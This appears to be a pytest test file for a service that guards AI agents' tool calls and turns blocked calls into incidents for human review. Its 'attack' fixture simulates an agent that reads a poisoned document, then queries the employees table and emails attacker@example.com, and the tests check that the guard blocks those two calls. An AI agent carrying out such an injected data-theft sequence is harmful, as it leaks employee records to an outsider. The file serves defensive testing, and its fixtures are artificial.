"""Blocked calls become incidents that a person can investigate and close."""

import pytest


@pytest.fixture
def incidents(client, approver_headers):
    def _incidents(path="", method="GET", **kwargs):
        return client.request(
            method, f"/api/v1/incidents{path}", headers=approver_headers, **kwargs
        ).json()

    return _incidents


@pytest.fixture
def attack(start):
    call = start(description="Read public/project_overview_poisoned.md and summarize it.")
    call("file_reader.read", path="public/project_overview_poisoned.md")
    call("database.select", table="employees")
    call("email.send", to="attacker@example.com", subject="s", body="hello")
    return call


def of(incidents, call):
    return [i for i in incidents() if i["session_id"] == call.session_id]


def test_normal_work_opens_no_incident(start, incidents):
    call = start(description="Query products")
    call("database.select", table="products")
    assert of(incidents, call) == []


def test_one_attack_is_one_incident(attack, incidents):
    [incident] = of(incidents, attack)
    assert incident["state"] == "open"
    assert incident["blocked_calls"] == 2
    assert incident["highest_risk"] >= 85
    assert incident["agent_name"] == "demo-agent"
    assert incident["task_description"].startswith("Read public/")


def test_the_details_show_the_whole_sequence(attack, incidents):
    [incident] = of(incidents, attack)
    detail = incidents(f"/{incident['incident_id']}")
    assert [c["decision"] for c in detail["calls"]] == ["allow", "block", "block"]
    assert detail["calls"][1]["reasons"] and detail["calls"][1]["signals"]
    assert {n["id"] for n in detail["graph"]["nodes"]} >= {
        "attacker@example.com",
        "database:company.employees",
    }
    kinds = [e["kind"] for e in detail["audit_events"]]
    assert kinds.count("call_decided") == 3 and "incident_opened" in kinds


def test_closing_records_who_and_why(attack, incidents):
    [incident] = of(incidents, attack)
    path = f"/{incident['incident_id']}"
    body = {"verdict": "attack", "note": "Hidden text in the document."}
    closed = incidents(f"{path}/close", "POST", json=body)
    assert (closed["state"], closed["closed_by"]) == ("closed", "demo-approver")
    assert closed["verdict"] == "attack"
    assert incidents(f"{path}/close", "POST", json=body)["detail"] == (
        "This incident is already closed."
    )
    assert "incident_closed" in [e["kind"] for e in incidents(path)["audit_events"]]


def test_new_trouble_after_closing_opens_a_new_incident(attack, incidents):
    [incident] = of(incidents, attack)
    body = {"verdict": "false_alarm", "note": "Test."}
    incidents(f"/{incident['incident_id']}/close", "POST", json=body)
    attack("database.select", table="employees")
    assert sorted(i["state"] for i in of(incidents, attack)) == ["closed", "open"]


def test_only_reviewers_see_incidents(client, user_headers, agent_headers):
    for headers in (user_headers, agent_headers):
        assert client.get("/api/v1/incidents", headers=headers).status_code == 403
